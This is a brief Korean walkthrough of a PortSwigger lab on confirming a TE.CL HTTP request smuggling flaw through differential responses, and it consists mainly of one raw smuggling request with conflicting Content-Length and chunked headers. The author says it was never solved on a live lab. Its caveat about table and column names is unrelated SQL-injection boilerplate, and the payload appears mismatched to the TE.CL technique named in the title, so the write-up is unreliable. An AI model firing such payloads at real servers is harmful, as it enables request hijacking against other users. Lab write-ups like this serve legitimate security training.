# HTTP 요청 스머글링: 응답 차이로 TE.CL 취약점 확인하기

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/finding/lab-confirming-te-cl-via-differential-responses)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

차등 응답으로 TE.CL 취약점을 확인한다.

## 풀이

프론트는 TE, 백엔드는 CL로 해석하게 만든다.

```
POST / HTTP/1.1
Host: VICTIM
Content-Length: 6
Transfer-Encoding: chunked

0

X
```

## 포인트

- 청크 종료(0) 이후 바이트가 다음 요청에 섞이는지로 판별.
